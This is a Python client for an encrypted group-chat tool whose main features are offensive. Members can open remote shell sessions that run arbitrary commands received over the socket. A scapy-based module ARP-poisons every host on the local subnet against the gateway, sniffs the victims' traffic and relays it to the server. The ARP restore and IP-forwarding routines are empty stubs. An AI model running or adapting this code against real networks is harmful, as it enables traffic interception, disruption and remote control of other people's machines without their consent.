# networking + extra functionality essentials
import socket,os,struct,json,ctypes,threading,subprocess,platform,getpass,time,ipaddress
from scapy.all import *
# cryptography essentials
from cryptography.hazmat.primitives.ciphers import Cipher,algorithms,modes
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import hashes,serialization
from cryptography.hazmat.primitives.kdf.hkdf import HKDF





class DB():
 @staticmethod
 def HELP():
  HEADER = '\033[95m'
  CMD = '\033[94m'
  DESC = '\033[92m'
  ENDC = '\033[0m'
  commands = [
      ("PUB", "send message to all members"),
      ("PRIV [user]", "send private message to member"),
      ("LS", "list all active members"),
      ("SHELL SHARE [pub/priv] [users(optional)]", "expose access to your system; optional users restrict access, default is public. PUB/PRIV manages whether all members or only scope specific member will have have capability of estabilishing shell session."),
      ("SHELL EXIT", "stop exposing your system"),
      ("SSH [user]", "open shell session to a user"),
      ("SYSTEMS", "list all exposed systems"),
      ("SHELLS", "list active shell sessions"),
      ("NET SHARE", "Exposing Network access"),
      ("NET STOP", "Terminating Network access"),
      ("EXIT / QUIT ", "Disconnect"),
      ("HELP", "display commands")
  ]
  print(f"{HEADER}{'COMMAND':<20}DESCRIPTION{ENDC}")
  print("-"*60)
  for cmd, desc in commands:
      print(f"{CMD}{cmd:<20}{DESC}{desc}{ENDC}")
 
 def EXIT(self):
  print("// Exiting Connecion...")
  time.sleep(0.5)
  self.kill.set()
  self.sk.sendall(self.craft({'type':"EXIT_MAIN"},self.crypto_key))
  try:
   self.sk.shutdown(socket.SHUT_RDWR)
  except OSError:
    pass
  finally: 
   self.sk.close()   
 kill=threading.Event()
 crypto_key=None
 sk:socket.SocketType;
 network_config={"netface":{},"sip":"","smac":"","gip":"","gmac":"","subnet":""}
 system_expose=False
 shell_mode=False
 room_mode=False
 sniff_mode=False
 poison_mode=False
 poisoned_nodes=[]
 shell_config={
   "sharer":None,
   "run-as":None,
   "id":None
 }
 privileged=False


class Crypto(DB):
 def encrypt(self,data,token):
  iv=os.urandom(12)
  cipher=Cipher(
   algorithms.AES128(token),
   modes.GCM(iv)
   ).encryptor()
  f_encrypted=cipher.update(data)+cipher.finalize()
  encrypted=iv+cipher.tag+f_encrypted
  return encrypted
 def decrypt(self,data,token):
  iv=data[0:12]
  tag=data[12:28]
  payload=data[28:]
  cipher=Cipher(
   algorithms.AES128(token),
   modes.GCM(iv,tag)
   ).decryptor()
  data_bytes=cipher.update(payload)+cipher.finalize()
  return data_bytes


class Crafters(Crypto):
 @staticmethod
 def recv_length(sock,n):
  len_len=n
  recvd_len_len=0
  recvd=b''
  while recvd_len_len<len_len:
   try:
    data=sock.recv(len_len-recvd_len_len)
   except (OSError,ConnectionResetError):
     return None
   if not data:
     return None
   recvd_len_len+=len(data)
   recvd+=data
  return recvd

 def craft(self,data,key=None)->bytes:
  _data:bytes=b'';
  if isinstance(data,dict):
   _data=json.dumps(data).encode()
  elif not isinstance(data,bytes) and isinstance(data,str):
   _data=data.encode() 
  else:
    _data=data 
  if key: 
   _data=self.encrypt(_data,key)
  data_len=struct.pack('!I',len(_data))
  to_send=data_len+_data
  return to_send
 
 def inbound_uncraft(self,sock,key=None)->dict:
    length=self.recv_length(sock,4)
    if not length:
      raise ConnectionResetError()
    data_length=struct.unpack('!I',length)[0]
    data_bytes=b''
    recvd_bytes_len=0
    while recvd_bytes_len < data_length:
      try:
       recvd=sock.recv(data_length-recvd_bytes_len)
      except (OSError,ConnectionResetError):
        raise ConnectionResetError()
      if not recvd:
        raise ConnectionResetError()  
      recvd_bytes_len+=len(recvd)
      data_bytes+=recvd
    if key:
     data_bytes=self.decrypt(data_bytes,key)
    formatted:dict=json.loads(data_bytes)
    return formatted
 
 def outbound_uncraft(self,sock,key=None,decode=True):
   length=self.recv_length(sock,4)
   if not length:
    raise OSError()
   l=struct.unpack('!I',length)[0]
   recvd_l=0
   recvd_b=b''
   while recvd_l<l:
    try:  
     recvd=sock.recv(l-recvd_l) 
    except (OSError,ConnectionResetError):
      recvd=b''
      break
    recvd_l+=len(recvd)
    recvd_b+=recvd
   if key:
    recvd_b=self.decrypt(recvd_b,key) 
   if decode: 
    return recvd_b.decode()
   return recvd_b

class Operations(Crafters):
 pass

class ShellHandlers(Crafters):
   
   def terminate_shell(self,chann_id,sharer):
     self.shell_mode=False
     return {
      'type':'SHELL_TERM_REQUEST',
      'connector':chann_id,
      'sharer': sharer
     }
     
   
   def shell_handle(self,data:dict):
      chann_id=data['id']
      cmd_raw=data['cmd']
      src=data['src']
   
    
      res=subprocess.run(
       cmd_raw,
       shell=True,
       text=True,
       check=False,
       capture_output=True
     )
      ssh_return=""+res.stdout+res.stderr
      self.sk.sendall(self.craft({
        'type':'SHELL_SESSION',
        'subtype':'STDOUT',
        'dir':'<--',
        'stdout':ssh_return,
        #src isset by server
        'id':chann_id,
        'dst':src
      },self.crypto_key))



   def shell_req_handler(self,data:dict):
    print(f'\n***Sys Access has been requested from {data["connector"]}!')
    if self.system_expose:
     print(f'\n***Sys Access has been Granted!')
    else:
      print(f"\n***Sys Access has been Denied!\n ***If you'd like to grant access type SHELL SHARE***")


   @staticmethod 
   
   @staticmethod
   def extract_stdout(resp:dict):
     if resp['type']=='SHELL_SESSION':
      executed_bin=resp['stdout']
      return executed_bin
     return None
   
   def shell_req_res(self,data):
      print(data)
      status=data['status']
      # work on hier
      if status=='TRUE':
       self.shell_mode=True
       self.shell_config["sharer"]=data["sharer"]
       self.shell_config["run-as"]=data["run-as"]
       self.shell_config["id"]=data["id"]
       print("\n***SHELL MODE ACTIVATED***")
       print(f"\n// You have access to {self.shell_config['sharer']}'s system.")
       print("\n// To exit shell mode type: EXIT")
       return 0
      msg=data['code']
      print(msg)

class InputValidation():
  @staticmethod
  def validate(protocol,cmd:list):
    if protocol=='PUB':
     if len(cmd)>1:
      return True
     return False
    elif  protocol=='PRIV':
      if len(cmd)>2:
       return True
      return False
    elif  protocol=='LS':
      return True
    elif protocol=='SHELL':
      if len(cmd)>=2:
       return True
    elif protocol=='SSH':
      if len(cmd)==2:
        return True
      return False
    elif protocol=='SYSTEMS':
     return True
    elif protocol=='SHELLS':
      if len(cmd)==2:
        return True
      return False
    elif protocol=='POISON':
      if len(cmd)>1:
        return True
      return False
    elif protocol=='NET':
      if len(cmd)>=2:
        return True
      return False
    elif protocol=='ROOM':
      if len(cmd)>=2:
        return True
      return False
    else:
      return True

#class as wrapper for protocol builder methods
class ProtocolEncapsMethods(ShellHandlers,DB):  
  @staticmethod
  def shell_req_encaps(cmd):
      return {
        'type':'SHELL_REQ',
        'target':cmd[0].strip()
      }
  
  @staticmethod 
  def shell_share_encaps(args):
      args=[arg.strip() for arg in args]
      scope=None
      subtype=args[0].upper() if args else 'PRIV'
      if subtype not in ('PRIV','PUB'):
       subtype='PRIV'
       scope=args
      else:
       scope=args[1:] if len(args)>1 else ['PUBLIC'] 
      return {
        'type':'SHELL_SHARE',
        'OS':platform.system(),
        'OS-RELEASE':platform.release(),
        'RUN-AS':getpass.getuser(),
        'scope':scope,
        'subtype':subtype.upper(),
     }
 
  def in_shell(self,command):
    sharer=self.shell_config['sharer']
    s_id=self.shell_config['id']
    cmd=command.strip()
    return {
       'type':'SHELL_SESSION',
       'subtype':'CMD',
       'dir':'-->',
       'cmd':cmd,
       'dst':sharer,
       'id':s_id
     }
  
  @staticmethod
  def priv_encaps(proto,cmd):
      return {
        'type':proto,
        'target':cmd[1].strip(),
        'payload':' '.join(cmd[2:]).strip()
      }
  @staticmethod
  def pub_encaps(proto,cmd):
    return {
      'type':proto,
      'payload':' '.join(cmd[1:]).strip()
    }
  @staticmethod
  def ls_encaps(proto):
   return {
     'type':proto
   }
  @staticmethod
  def sys_encaps(proto):
    return {
      'type':proto
    }
  @staticmethod
  def shells_encaps(proto):
    return {
      'type':proto
    }
  
  @staticmethod
  def poison_encaps(target):
    return {
      'type':'POISON_REQ',
      'target':target
    }
  
  @staticmethod
  def exit_poison():
    return {
      'type':'POISON_EXIT'
    }

  def cr_room(self,user_input):
    name=user_input[1]
    return {
      'type':"CR_ROOM",
      'name':name
    }
  def del_room(self,user_input):
    name=user_input[1]
    return {
      'type':"DEL_ROOM",
      "name":name
    }
  def join_room(self,user_input):
    name=user_input[1]
    return {
      'type':'JOIN_ROOM',
      'name':name
    }
  
  def leave_room(self,user_input):
    name=user_input[1]
    return {
      'type':'LEAVE_ROOM',
      'name':name
    } 
  def chat_room(self,user_input):
    return {
      'type':'CHAT_ROOM',
      'msg':" ".join(user_input)
    }
  
  def cancel_shell_share(self):
    self.system_expose=False
    return {
      'type':'CANCEL_SHELL_SHARE'
    }
  
  def net_share(self,user_input):
    if not self.privileged:
      print("[!] For network sharing you must run program as root user!")
      return 1
    return {
      'type':"NET_SHARE",
      'scope':[user.strip() for user in user_input[2:]]
    }
  
  def net_stop(self,user_input):
    if not self.poison_mode:
      print("[!] Network has not been exposed yet!\n")
      return 0
    self.poison_mode=False
    # sends NET_STOP cmd to server.
    # server validates and send back "POISON_EXIT" protocol
    # POISON_EXIT exeutes poison_deactivate() 
    # poison_deactivate() termiantes all poisonning threads
    return {
      "type":"NET_STOP"
    }
      
  def nets(self):
    return {
      'type':'NETS'
    }

  


#class as wrapper for protocol encapsulation metthods for specific use
class ProtocolEncaps(ProtocolEncapsMethods,InputValidation):     
  def encaps(self,data:str):
   user_input=[ui.strip() for ui in data.split(' ')]
   proto=user_input[0].upper().strip()
   if not self.sniff_mode and not self.shell_mode:
    if not self.validate(proto,user_input):
      return None
    if proto=='PUB':
      return self.pub_encaps(proto,user_input)
    if proto=='PRIV':
        return self.priv_encaps(proto,user_input)
    if proto=='LS':
      return self.ls_encaps(proto)
    if proto=='ROOM':
      return self.cr_room(user_input)
    if proto=='SHELL':
        if user_input[1].upper()=='SHARE': 
          self.system_expose=True  
          return self.shell_share_encaps(user_input[2:])
        else:
          return self.cancel_shell_share()
    if proto=='SSH':
      return self.shell_req_encaps(user_input[1:])
    if proto=='SYSTEMS':
      return self.sys_encaps(proto)  
    if proto=='SHELLS':
      return self.shells_encaps(proto)
    if proto=='NETS':
      return self.nets()
    if proto=='POISON':
      return self.poison_encaps(user_input[1])
    if proto=="NET":
      if user_input[1].upper()=="SHARE":
        return self.net_share(user_input)
      else:
        return self.net_stop(user_input)
   elif self.shell_mode:
     if proto in ('EXIT','Q','QUIT'):
      return self.terminate_shell(self.shell_config['id'],self.shell_config['sharer'])
     else:
      return self.in_shell(data)
   elif self.sniff_mode:
     if proto in ('EXIT','Q','QUIT'):
       return self.exit_poison()
   raise ValueError()

class Poison(Crafters):
  def _windows(self):
      output=subprocess.run(
        "ipconfig",
        shell=True,
        capture_output=True,
        text=True).stdout

      save=False
      for line in output.splitlines():
        if self.network_config['gip'] and self.network_config['subnet']:
          break
        if self.network_config['sip'] in line:
          save=True
          continue
        if save: 
          if "Gateway" in line and not self.network_config['gip']:
            self.network_config['gip']=line.split()[-1]
          if "Subnet" in line and not self.network_config['subnet']:
            self.network_config['subnet']=line.split()[-1]
    
    
  def _linux(self):
      output=subprocess.run(
        "ip r",
        shell=True,
        capture_output=True,
        text=True).stdout
      # getting gateway ip
      for line in output.splitlines():
        if "default" in line and self.network_config['sip'] in line:
            self.network_config['gip']=line.split(" ")[2]
            break
        
      # getting subnet
      output=subprocess.run(
        "ip -4 addr",
        shell=True,
        capture_output=True,
        text=True
      ).stdout
      for line in output.splitlines():
        if self.network_config['sip'] in line:
         #regex source stackoverflow
         match=re.search(r'inet \S+/(\d{1,2})',line)
         if match:
           prefix=int(match.group(1))
           self.network_config["subnet"]=str(ipaddress.IPv4Network(f"0.0.0.0/{prefix}").netmask)
           break
  
  def _ios(self):
    #implementation for ios
    pass
  
  def enable_ip_forwarding(self):
    pass

  def prolog(self):    
    self.network_config["sip"]=self.sk.getsockname()[0] #self ip
    mac = uuid.getnode()
    self.network_config['smac']=':'.join(f'{c:02x}' for c in (
            (mac >> 40) & 0xff, (mac >> 32) & 0xff, (mac >> 24) & 0xff,
            (mac >> 16) & 0xff, (mac >> 8) & 0xff, mac & 0xff)) # self mac
    is_windows=True if "win" in sys.platform.lower() else False
    if is_windows:
      self._windows()
    else:
      self._linux()

    subprocess.run(
        f"ping -n 2 {self.network_config['gip']}" if is_windows else f"ping -c 2 {self.network_config['gip']}",
        shell=True,
        capture_output=False,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL
      ) 
    
    output=subprocess.run(
        "arp -a",
        shell=True,
        capture_output=True,
        text=True
      ).stdout
    

    for line in output.splitlines():
        if self.network_config['gip'] in line:
          match = re.search(r'([0-9a-fA-F]{2}[:-]){5}([0-9a-fA-F]{2})', line)
          if match:
            self.network_config['gmac'] = match.group(0).replace('-', ':').lower()
            break

    prefix=ipaddress.IPv4Network(f"0.0.0.0/{self.network_config['subnet']}", strict=False).prefixlen
    interface=ipaddress.IPv4Interface(f"{self.network_config['sip']}/{prefix}")
    
    self.network_config['netface']=interface 
    
    
   
  def active_nodes(self):
      # ALERT: [!!!!!] FUNCTION IS INACTIVE.
      # removed from program 22 june. 
      # i changed program logic to arp and poison instantly instead of first arping and then posioning.
      actives=[]
      broadcast="FF:FF:FF:FF:FF:FF"
      print("Starting arp scanning for active hosts!\n")
      for host in self.network_config['netface'].network.hosts():
        print(f"[!] scan for host {host}!!! \n")
        try_per_host=3
        frame=Ether(dst=broadcast)/ARP(op='who-has',pdst=str(host))
        while try_per_host:
          response=srp1(frame,timeout=1.5) # wait for 1.2 seconds
          if response:
            actives.append(str(host))
            break 
          try_per_host-=1    
      return actives


  def get_mac(self,ip):
    tries=3
    frame=Ether(dst="FF:FF:FF:FF:FF:FF")/ARP(op='who-has',pdst=ip)
    while tries:
       response=srp1(frame,timeout=0.7,verbose=0)
       if response:
          return response[Ether].src 
       tries-=1    
    return None

  
  def poison_system(self,ip,mac):
    # THIS function is being executed per active host in background
    smac=self.network_config['smac']
    gw_ip=self.network_config['gip']
    gw_mac=self.network_config['gmac']
    frame_for_system=Ether(dst=mac)/ARP(op='is-at',hwdst=mac,hwsrc=smac,psrc=gw_ip,pdst=ip)
    frame_for_gateway=Ether(dst=mac)/ARP(op='is-at',hwdst=gw_mac,hwsrc=mac,psrc=ip,pdst=gw_ip)
    try:
      while self.poison_mode:
        sendp(frame_for_system,verbose=0)
        sendp(frame_for_gateway,verbose=0)
        time.sleep(10)
    except:
      print("Failed to send ARP Frames\n")
      sys.exit(1)
    return 0  
          
  def poison_network(self,routine:threading.Event):
      # check if poison mode. poison mode might be canceled in the middle of process
      targets=[]
      for host in self.network_config['netface'].network.hosts():
        if not self.poison_mode:
          break
        target_ip=str(host)
        if target_ip==self.network_config['gip']:
          continue
        # maximum seconds get_mac might take is 4.5 seconds. 
        target_mac=self.get_mac(target_ip)
        if target_mac:
        #for each active node, thread is running. poisons node <---> poisons gateway
         targets.append(target_ip)
         threading.Thread(target=self.poison_system,args=(target_ip,target_mac,),daemon=True).start()
      self.poisoned_nodes=targets
      routine.set()
        


  def stop_sniff(self,packet):
    if not self.poison_mode:
      return False
    return True
  
  
  def sniff_callback(self,packet):
    data={
      'type':"POISON_TRAFFIC",
      "payload":"", 
    }
    match packet:
      case _ if packet.haslayer(IP) and packet.haslayer(TCP):
       data['payload']=self._handle_tcp_packet(packet[IP],packet[TCP])    
      case _ if packet.haslayer(IP):
       data['payload']=self._handle_generic_ip_packet(packet[IP])

    self.sk.sendall(self.craft(data,self.crypto_key))



  def _handle_tcp_packet(self, ip_layer, tcp_layer):
    return f"[TCP] {ip_layer.src}:{tcp_layer.sport}\n ───> {ip_layer.dst}:{tcp_layer.dport} [Flags: {tcp_layer.underlayer.sprintf('%TCP.flags%')}]"
        

  def _handle_generic_ip_packet(self, ip_layer):
     return f"[{ip_layer.proto}] {ip_layer.src} ───> {ip_layer.dst}"

   
  
  def install_sniffer(self,data,routine:threading.Event):
    routine.wait()
    traffic_filter=" or ".join(f"host {ip}" for ip in self.poisoned_nodes)
    sniff(
      filter=traffic_filter,
      prn=self.sniff_callback,
      stop_filter=self.stop_sniff,
      store=0
    )


    # craft POISON_TRAFFIC Protocol {type:POISON_TRAFFIC,payload,target}
    
    # check if poison mode on
    # !!! multiply members should be able to install sniffer !!!

    
    # send poisoning traffic TO SERVER
    # SERVER TRACKS LISTENERS AND FORWARDS to them
    # no local tracking of listeners. better.
    
    pass

  
    

  def restore(self):
    # terminate all active posining threads
    # restore arp table on active nodes + gateway

    pass

class PoisonHandlers(Poison):
  @staticmethod
  def sniff(data):
    payload=data['payload']
    print(payload)

  def poison_activate(self,data):
    if not self.poison_mode:
      #first ever request after net share
      self.poison_mode=True
      self.enable_ip_forwarding()
      self.prolog()
      poison_routine=threading.Event()
      threading.Thread(target=self.poison_network,args=(poison_routine,),daemon=True).start() # creates background threaads for each connected system to poison
      # [IMPROVEMENT] HERE I COULD CREATED THREAD WHICH WOULD CHECK WHETHER POISONED NODES ARE STILL ACTIVE.
      thSniffer=threading.Thread(target=self.install_sniffer,args=(data,poison_routine),daemon=True)
      thSniffer.start()
    

  def poison_deactivate(self,data):
   
      # disable ipforwarding
      self.poison_mode=False
      self.restore()
    
class GeneralHandlers():
  @staticmethod
  def pub_handler(data:dict):
    print(f'\n{data["src"]}: {data["payload"]}')
  @staticmethod
  def priv_handler(data:dict):
   src=data['src']
   print(f'\n*{src}*: {data["payload"]}')
  
  @staticmethod
  def ls_handler(data:dict):
    print(f"\n{data['payload']}")
              
  @staticmethod
  def msg_handler(data:dict):
    msg=data['payload']
    print(f"\n{msg}")
  @staticmethod
  def get_shell(data:dict):
    print(f"\n{data['stdout']}")
  
  

class ProtocolDecaps(GeneralHandlers,ShellHandlers,PoisonHandlers,Crypto):
  def proto_handler(self,data:dict): 
    proto=data['type']
    if proto=='SERVER_TERMINATION':
      self.EXIT()
    if proto=='POISON_REQ':
      self.poison_activate(data)
    elif proto=='POISON_EXIT':
      self.poison_deactivate(data)
    if not (self.shell_mode or self.sniff_mode):
      if proto=='PUB':
        self.pub_handler(data)
      elif proto=='PRIV':
        self.priv_handler(data)
      elif proto=='SHELL_REQ':
        self.shell_req_handler(data)
      elif proto=='MSG':
        self.msg_handler(data)
      elif proto=='LS':
        self.ls_handler(data)       
      elif proto=='SHELL_RESP':
       self.shell_req_res(data)
      elif proto=='SHELL_SESSION':
       self.shell_handle(data)
      elif proto=='POISON_RES':
        if data['status']=='success':
          self.sniff_mode=True
          print(f"{data['target']}'s network is being poisoned...\n") 
        else:
          output=""
          if not data['status_code']:
            output=f"[!] {data['target']}'s network has not been exposed!\n"
          else:
            output=f"[!] You are not included in scope!\n"  
          print(output)

      elif proto=='POISON_TRAFFIC':
        self.sniff(data)
    elif self.shell_mode and proto=='SHELL_SESSION':
        subtype=data['subtype']
        if subtype=='STDOUT':
          self.get_shell(data)
        else:
          self.shell_handle(data)
    elif self.sniff_mode and proto=='POISON_TRAFFIC': 
      self.sniff(data)
      


class Protocol(ProtocolEncaps,ProtocolDecaps):
  IS_WRAPPER=True
class Security(Protocol):
 def encrypt_session(self,session):
  print('Exchanging encryption keys...')
  time.sleep(0.5)
  private_key_local=ec.generate_private_key(ec.SECP256R1())
  public_key_local=private_key_local.public_key().public_bytes(
    encoding=serialization.Encoding.PEM,
    format=serialization.PublicFormat.SubjectPublicKeyInfo
  )
  pub_key_server=self.outbound_uncraft(session,decode=False)
  session.sendall(self.craft(public_key_local))
  shared_sec=private_key_local.exchange(ec.ECDH(),serialization.load_pem_public_key(pub_key_server))
  print("// Connection has been encrypted successfully!")
  return HKDF(
   algorithm=hashes.SHA256(),
   length=16,
   salt=None,
   info=b'Exchange'
  ).derive(shared_sec)
  

class Auth(Security):
  def info(self):
    print("[!] Warning:")
    print("[!] Group access requires authentication!")
    print("[!] Password Hint: EYES WIDE SHUT...")
  def authenticate(self,session,key):
    self.register_as(session,key)
    self.info()
    self.send_password(session,key)
    return self.resp(session,key)
   
  def resp(self,session,key):
    extracted=self.outbound_uncraft(session,key,decode=True)
    print(extracted)
    if 'failure' in extracted.lower():
      return False
    return True 
    
  def send_password(self,session,key):
    password=input("Enter Password: ").encode('utf-8')
    data=self.craft(password,key)
    session.send(data)
  
  def register_as(self,session,key):
    registered=False
    while not registered:
      username=input('WHO_ARE_YOU?: ').encode('utf-8')
      data=self.craft(username,key)
      session.send(data)
      msg=self.outbound_uncraft(session,key,decode=True)
      if not 'success' in msg:
        print(msg)
        continue
      registered=True

class Client(Auth):
 def __init__(self):
  self.sk=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
  if 'win' in platform.system().lower():
    if ctypes.windll.shell32.IsUserAnAdmin()!=0:
      self.privileged=True
  else:
    if os.getuid()==0:
      self.privileged=True
 
 
 def check_status(self,sock):
   if 'error' in self.outbound_uncraft(sock,decode=True).lower():
    return False
   return True
 
 def initiate(self):
    server_ip=input("Server IP: ")
    server_port=int(input("Server Port: "))
    self.sk.connect((server_ip,server_port))
    # if not self.check_status(self.sk):
    #   print("ran")
    #   self.sk.close()
    #   raise PermissionError() 
    # 
    #     
    self.crypto_key=self.encrypt_session(self.sk)
    authenticated=self.authenticate(self.sk,self.crypto_key)
    if not authenticated:
      raise  PermissionError()
   
  
 def send(self):
   try: 
    while not self.kill.is_set():
      data=""
      if not (self.shell_mode or self.sniff_mode):
        data=input("\n>>> ")

      elif self.shell_mode:
        data=input(f"\n{self.shell_config['run-as']}# ")
      
      if data.upper()=='HELP' and not self.shell_mode:
        self.HELP()
        continue
      if data.upper() in ("EXIT",'QUIT') and not (self.shell_mode or self.sniff_mode):
        self.EXIT()
        break
      try:
       formatted=self.encaps(data)
       if not formatted:
         raise ValueError()
       elif isinstance(formatted,int):
         #returned int value is handled locally. should not be trasnmitted
         continue
      except ValueError:
        print('\n// Unknown Protocol.type HELP to list available Commands.')
        continue
      data_to_send=self.craft(formatted,self.crypto_key)
      try:
       self.sk.sendall(data_to_send)
      except (OSError,BrokenPipeError):
        print("// Connection is closed!")
        break
   except KeyboardInterrupt:
     print("send keyboard interrupt")
     self.EXIT()

 def recv(self):
  try: 
   while not self.kill.is_set():
     try:
      formatted=self.inbound_uncraft(self.sk,self.crypto_key)
     except (OSError,ConnectionResetError):
      break 
     self.proto_handler(formatted)
  except KeyboardInterrupt:
    print("recv keyboard interrupt")
    self.EXIT() 

 def activate(self):
   try:
    self.initiate()
   except (ConnectionError,PermissionError,RuntimeError) as ERROR:
     if isinstance(ERROR,ConnectionError):
       print("Connection Error! Server might be down. (Contact If Necessary)")
       return 1
     elif isinstance(ERROR,PermissionError):
       print("Authentication Failure! Check Documentation: http://192.168.145.241:8888/")
       return 1
     elif isinstance(ERROR,RuntimeError):
       print("Encryption Error! (Contact If Necessary)")
       return 1

   threading.Thread(target=self.send,daemon=False).start()
   threading.Thread(target=self.recv,daemon=False).start()
     
if __name__=='__main__':
   cli=Client()
   cli.activate()

